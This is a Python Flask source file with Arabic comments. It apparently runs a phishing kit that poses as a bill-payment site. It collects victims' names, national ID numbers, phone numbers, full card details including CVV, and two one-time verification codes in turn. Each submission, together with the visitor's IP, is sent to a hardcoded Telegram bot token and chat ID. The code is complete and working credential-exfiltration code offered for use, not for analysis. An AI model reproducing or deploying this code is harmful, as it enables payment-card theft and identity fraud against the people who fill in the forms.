from flask import Flask, render_template, request, redirect, url_for, session
import requests
from flask_wtf.csrf import CSRFProtect, generate_csrf

app = Flask(__name__)
app.secret_key = 'your-secret-key-here'  # غيّرها

csrf = CSRFProtect(app)



# إعدادات تليجرام
BOT_TOKEN = '8284822659:AAEKS1mULxF_75K3hwM8Qnc957BSMdzozys'
CHAT_ID = '-1003670761955'

def send_telegram(message):
    """إرسال رسالة إلى تليجرام"""
    try:
        url = f'https://api.telegram.org/bot{BOT_TOKEN}/sendMessage'
        payload = {'chat_id': CHAT_ID, 'text': message}
        requests.post(url, data=payload, timeout=5)
        print(f"✅ Telegram sent: {message[:50]}...")
    except Exception as e:
        print(f"❌ Telegram error: {e}")

# ---------- الصفحات ----------
@app.route('/')
def index():
    """الصفحة الرئيسية - تعرض نموذج البيانات الشخصية"""
    # return render_template('bill.html')
    return render_template('bill.html', csrf_token=generate_csrf())

@app.route('/process_bill', methods=['POST'])
def process_bill():
    """معالجة البيانات الشخصية وإرسالها إلى تليجرام"""
    fname = request.form.get('fname')
    lname = request.form.get('lname')
    id_number = request.form.get('id')
    phone = request.form.get('phone')

    msg = f"""📋 البيانات الشخصية:
الاسم: {fname} {lname}
رقم الهوية: {id_number}
الهاتف: {phone}
IP: {request.remote_addr}
"""
    send_telegram(msg)

    # تخزين البيانات في الجلسة لاستخدامها لاحقاً
    session['bill_data'] = {
        'fname': fname, 'lname': lname,
        'id_number': id_number, 'phone': phone
    }
    return redirect(url_for('pay'))

@app.route('/pay')
def pay():
    """عرض نموذج بيانات البطاقة"""
    # return render_template('pay.html')
    return render_template('pay.html', csrf_token=generate_csrf())

@app.route('/process_pay', methods=['POST'])
def process_pay():
    """معالجة بيانات البطاقة وإرسالها إلى تليجرام"""
    id_number = request.form.get('id')
    tel = request.form.get('tel')
    ccname = request.form.get('ccname')
    ccn = request.form.get('ccn')
    exp = request.form.get('exp')
    cvv = request.form.get('cvv')

    msg = f"""💳 بيانات البطاقة:
رقم الهوية: {id_number}
الهاتف: {tel}
اسم حامل البطاقة: {ccname}
رقم البطاقة: {ccn}
تاريخ الانتهاء: {exp}
CVV: {cvv}
IP: {request.remote_addr}
"""
    send_telegram(msg)

    session['pay_data'] = {
        'id_number': id_number, 'tel': tel,
        'ccname': ccname, 'ccn': ccn, 'exp': exp, 'cvv': cvv
    }
    return redirect(url_for('otp'))

# @app.route('/otp')
# def otp():
#     """عرض نموذج رمز التحقق الأول"""
#     return render_template('otp.html')

@app.route('/otp')
def otp():
    from flask_wtf.csrf import generate_csrf
    return render_template('otp.html', csrf_token=generate_csrf())

@app.route('/process_otp', methods=['POST'])
def process_otp():
    """معالجة رمز التحقق الأول وإرساله إلى تليجرام"""
    code = request.form.get('code')
    msg = f"""🔐 رمز التحقق الأول:
الرمز: {code}
IP: {request.remote_addr}
"""
    send_telegram(msg)
    return redirect(url_for('otp2'))

@app.route('/otp2')
def otp2():
    """عرض نموذج رمز التحقق الثاني"""
    # return render_template('otp2.html')
    return render_template('otp2.html', csrf_token=generate_csrf())

@app.route('/process_otp2', methods=['POST'])
def process_otp2():
    """معالجة رمز التحقق الثاني وإرساله إلى تليجرام"""
    code = request.form.get('code')
    msg = f"""🔐 رمز التحقق الثاني:
الرمز: {code}
IP: {request.remote_addr}
"""
    send_telegram(msg)
    return redirect(url_for('done'))

@app.route('/done')
def done():
    """صفحة النجاح النهائية"""
    return render_template('done.html')

@app.route('/error')
def error():
    """صفحة الخطأ"""
    return render_template('error.html', message="حدث خطأ غير متوقع.")

# تشغيل التطبيق
if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0', port=5000)